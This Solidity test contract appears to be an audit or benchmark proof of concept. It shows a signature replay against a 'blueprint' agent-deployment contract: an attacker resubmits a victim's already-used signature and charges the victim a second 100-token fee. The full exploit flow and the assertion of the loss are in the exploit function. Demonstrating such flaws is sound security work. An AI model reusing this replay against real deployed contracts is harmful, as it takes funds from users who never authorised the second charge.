// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_439_L02_r1 is ExhibitHarness {
    uint256 internal constant BOB_PK = 0xB0B;
    uint256 internal constant CAROL_PK = 0xCA201;
    bytes32 internal reqId;

    function _setup(address bob) internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(bob, 1000e18);
        vm.prank(bob);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(bob);
        reqId = blueprint.createAgentWithToken(
            projectId, "proposal", workerAddress, "url", address(mockToken)
        );
    }

    function _sign() internal view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            projectId, "updated", "app.crestal.network"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(BOB_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        address bob = vm.addr(BOB_PK);
        address carol = vm.addr(CAROL_PK);

        _victim(bob);
        _attacker(carol);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setup(bob);
        bytes memory sig = _sign();

        // Legitimate relayer Alice submits Bob's signature once.
        vm.prank(address(0xA11CE1));
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, reqId, "updated", sig
        );

        uint256 balBefore = mockToken.balanceOf(bob);

        // Carol replays the exact same signature from a different account.
        vm.prank(carol);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, reqId, "updated", sig
        );

        uint256 balAfter = mockToken.balanceOf(bob);
        assertEq(balBefore - balAfter, 100e18, "replay did not charge Bob");
    }
}
